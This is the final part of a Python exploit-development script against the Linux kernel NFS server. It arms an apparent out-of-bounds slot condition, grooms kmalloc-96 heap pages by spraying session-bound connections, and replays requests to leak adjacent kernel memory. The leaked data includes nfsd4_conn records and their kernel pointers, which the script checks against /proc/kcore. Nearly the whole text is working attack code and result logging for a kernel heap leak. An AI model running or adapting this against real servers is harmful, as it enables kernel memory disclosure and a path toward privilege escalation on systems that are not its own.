                        L("[v%02d] %s -> kcore changed in %d bytes"
                          % (attempt, acts[-1], len(diff_bytes(A0, A1))))
                        break
            if A1 == A0 and spray:
                for x in spray:
                    x["c"].close()
                spray = []
                A1 = kc.read(taddr + 0x47, DATALEN)
                acts.append("closed the groom sockets -> freed %d nfsd4_conn"
                            % groom)
                L("[v%02d] %s -> kcore changed in %d bytes"
                  % (attempt, acts[-1], len(diff_bytes(A0, A1))))
        if A1 == A0:
            L("[v%02d] next page unchanged by %d perturbations -> disarm, next"
              " victim" % (attempt, len(acts)))
            sqd = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
            seq(nf, sid, sqd, 1, w, disarm_tag())
            continue

        # ---- second blob: does it track the live page?
        sq3, st3, blob1, full1, _ = replay_exact(nf, sid, t, taddr, kc)
        A2 = kc.read(taddr + 0x47, DATALEN)
        bd = diff_bytes(blob0, blob1)
        kd = diff_bytes(A0, A1)          # the perturbation's own kcore delta
        L("[v%02d] replay#2 seqid=%#x status=%s blob=%d ; blob delta=%d ; kcore"
          " delta over the same interval=%d ; same indices: %s ; same values:"
          " %s ; blob1==kcore: %s"
          % (attempt, sq3, sname(st3), len(blob1), len(bd), len(kd),
             set(i for i, _, _ in bd) == set(i for i, _, _ in kd), bd == kd,
             blob1 == A2))
        for i, a, b in bd[:10]:
            L("       blob+%#05x %02x -> %02x%s"
              % (i, a, b, "  (next page +%#x)" % (i - nxt) if i >= nxt else ""))
        # ---- free side: closing the bound sockets frees the nfsd4_conns
        bd2, kd2, blob2 = [], [], blob1
        if keep:
            for x in keep:
                x["c"].close()
            # conn/xprt teardown is deferred (xprt -> rcu -> nfsd4_conn_lost),
            # so poll for up to 4 s instead of guessing a sleep
            A3 = kc.read(taddr + 0x47, DATALEN)
            t_wait = time.time()
            while A3 == A2 and time.time() - t_wait < 4.0:
                time.sleep(0.2)
                A3 = kc.read(taddr + 0x47, DATALEN)
            L("[v%02d] free-side: waited %.1fs for the deferred conn teardown"
              % (attempt, time.time() - t_wait))
            sq4, st4, blob2, full2, _ = replay_exact(nf, sid, t, taddr, kc)
            A4 = kc.read(taddr + 0x47, DATALEN)
            bd2 = diff_bytes(blob1, blob2)
            kd2 = diff_bytes(A2, A3)
            L("[v%02d] free-side: closed %d bound sockets -> kcore delta=%d ;"
              " blob delta=%d ; same indices: %s ; same values: %s ;"
              " blob2==kcore: %s" % (attempt, len(keep), len(kd2), len(bd2),
                                     set(i for i, _, _ in bd2) ==
                                     set(i for i, _, _ in kd2), bd2 == kd2,
                                     blob2 == A4))
            for i, a, b in bd2[:8]:
                L("       blob+%#05x %02x -> %02x%s"
                  % (i, a, b, "  (next page +%#x)" % (i - nxt) if i >= nxt else ""))
        L("[v%02d] blob0[%#x:%#x]=%s" % (attempt, nxt, nxt + 0x20,
                                         blob0[nxt:nxt + 0x20].hex()))
        L("[v%02d] blob1[%#x:%#x]=%s" % (attempt, nxt, nxt + 0x20,
                                         blob1[nxt:nxt + 0x20].hex()))
        recs = conn_recs(blob1, start=nxt, step=1)
        L("[v%02d] conn-shaped records exposed in the leaked next-page slice=%d"
          % (attempt, len(recs)))
        for r in recs[:6]:
            L("       page+%#04x xp=%#x nx=%#x pr=%#x cb=%#x ses=%#x flags=%d"
              % (r["o"] - nxt, r["xp"], r["nx"], r["pr"], r["cb"], r["ses"],
                 r["flags"]))
        okn, fails, t_last = 0, [], time.time()
        for i in range(int(nrep)):
            try:
                sqi, sti, bi, fi, _ = replay_exact(nf, sid, t, taddr, kc)
            except RuntimeError as exc:
                fails.append((i, str(exc)[:100]))
                break
            Ki = kc.read(taddr + 0x47, DATALEN)
            Ki2 = kc.read(taddr + 0x47, DATALEN)
            okn += bool(bi) and (bi == Ki or bi == Ki2)
            if not (bi and (bi == Ki or bi == Ki2)):
                fails.append((i, "blob!=kcore (%d bytes)" % len(bi)))
            t_last = time.time()
        L("[v%02d] %d consecutive replays: %d byte-identical to kcore ;"
          " failures=%d %s" % (attempt, nrep, okn, len(fails), fails[:4]))
        sqd = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
        std = seq(nf, sid, sqd, 1, w, disarm_tag())[0]
        td = P.read_slot(kc, taddr)
        L("[v%02d] disarm %s ; t uid=%#x gi=%#x datalen=%d ; arm->last replay"
          " %.2fs" % (attempt, sname(std), td["uid"], td["gi"], td["datalen"],
                      t_last - t_arm))
        with open(os.path.join(HERE, "tail_emp_live.json"), "w") as fh:
            json.dump(dict(sid=sid.hex(), t=t, w=w, taddr=taddr, next_page=npg,
                           next_kind=kind, next_off=nxt, replay_seqid=sq,
                           blob_len=len(blob0), exact0=blob0 == A0,
                           exact1=blob1 == A2, changed=len(bd),
                           changed_idx=[i for i, _, _ in bd], deltas=bd,
                           delta_equal=(bd == kd), drc_ok=okn, nrep=nrep,
                           perturbations=acts, secs=round(t_last - t_arm, 2),
                           delta2=bd2, delta2_equal=(bd2 == kd2),
                           blob0_head=blob0[nxt:nxt + 0x40].hex(),
                           blob1_head=blob1[nxt:nxt + 0x40].hex(),
                           blob2_head=blob2[nxt:nxt + 0x40].hex()), fh, indent=1)
        with open(os.path.join(HERE, "tail_emp_live.bin"), "wb") as fh:
            fh.write(blob0 + blob1 + blob2 + A0 + A1)
        return 0
    L("[live] no perturbable victim in %d sessions (groom=%d)"
      % (maxvictims, groom))
    return 4


# ================================================================== mode: adj
def mode_adj(n=10, groom="none", nconn=64, nslot=42):
    """Task 5: classify the physical page that follows the kmalloc-96 page
    holding the 0xF60 slot.  kcore only (no OOB write), so every attempt
    survives; conn records are reported with page offset and links."""
    kc = KCore()
    hit, kinds, rows = 0, {}, []
    for a in range(int(n)):
        try:
            nf = RPC()
            clid = exchange_id(nf)
            conns = []
            if groom == "preconn":
                s0, _ = create_sess(nf, clid, nslot)
                conns = spray_conns(s0, int(nconn))
                L("[a%02d] groom: %d BIND_CONN_TO_SESSION before the victim"
                  " (%d bound)" % (a, int(nconn),
                                   sum(1 for x in conns if x["status"] == 0)))
            t0 = time.time()
            sid, _ = create_sess(nf, clid, nslot)
            prime(nf, sid, nslot, uid0=5000 + 100 * (a % 40))
            sess, _ = P.find_session(kc, sid)
            if not sess:
                rows.append(dict(a=a, err="session not in kcore"))
                nf.close()
                continue
            m = map_slots(kc, sess, nslot)
            t, w = find_tail(m)
            if t is None:
                rows.append(dict(a=a, err="no 0xF60 slot", pages=page_counts(m)))
                L("[a%02d] pages=%s -> no 0xF60 slot (%.1fs)"
                  % (a, page_counts(m), time.time() - t0))
                nf.close()
                for x in conns:
                    x["c"].close()
                continue
            npg = (m[t]["addr"] & ~0xFFF) + 0x1000
            kind, info = classify2(kc, npg)
            kinds[kind] = kinds.get(kind, 0) + 1
            hit += (kind == "a")
            recs = info.get("recs", [])
            own = [i for i, s_ in enumerate(m) if s_["page"] == npg]
            rows.append(dict(a=a, sid=sid.hex(), t=t, w=w, taddr=m[t]["addr"],
                             pages=page_counts(m), next_page=npg, kind=kind,
                             nconn=len(recs), own_in_next=own,
                             slot_like=len(info.get("slots", [])),
                             recs=recs, secs=round(time.time() - t0, 2)))
            L("[a%02d] t=%d@%#x pages=%s | next %#x -> kind=%s conns=%d"
              " slot-like=%d own-in-next=%d (%.1fs)"
              % (a, t, m[t]["addr"], page_counts(m), npg, kind, len(recs),
                 len(info.get("slots", [])), len(own), time.time() - t0))
            for rec in recs[:8]:
                L("       conn page+%#04x xp=%#x nx=%#x pr=%#x cb=%#x"
                  " cn_session=%#x flags=%d"
                  % (rec["o"], rec["xp"], rec["nx"], rec["pr"], rec["cb"],
                     rec["ses"], rec["flags"]))
            L("       running (a)=%d/%d kinds=%s" % (hit, a + 1, kinds))
            nf.close()
            for x in conns:
                x["c"].close()
        except (OSError, RuntimeError) as exc:
            L("[a%02d] ABORT %r" % (a, exc))
            rows.append(dict(a=a, err=repr(exc)))
            break
    L("")
    L("[adj] groom=%s attempts=%d (a)=%d rate=%.3f kinds=%s"
      % (groom, len(rows), hit, hit / float(max(1, len(rows))), kinds))
    with open(os.path.join(HERE, "tail_emp_adj_%s.json" % groom), "w") as fh:
        json.dump(dict(groom=groom, nconn=int(nconn), rows=rows, hit=hit,
                       kinds=kinds), fh, indent=1)
    return 0


MODES = dict(find=mode_find, arm=mode_arm, live=mode_live, adj=mode_adj)


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "find"
    args = sys.argv[2:]
    conv = (lambda x: x) if mode == "adj" else int
    out = os.environ.get("TAIL_OUT", "tail_emp_%s.log" % mode)
    _fh[0] = open(os.path.join(HERE, out), "w")
    t0 = time.time()
    try:
        L("# mode=%s args=%s host=%s:%d datalen=%d"
          % (mode, args, HOST, PORT, DATALEN))
        rc = MODES[mode](*[conv(x) for x in args])
    finally:
        L("[%.1fs]" % (time.time() - t0))
        _fh[0].close()
        _fh[0] = None
    return rc


if __name__ == "__main__":
    sys.exit(main())
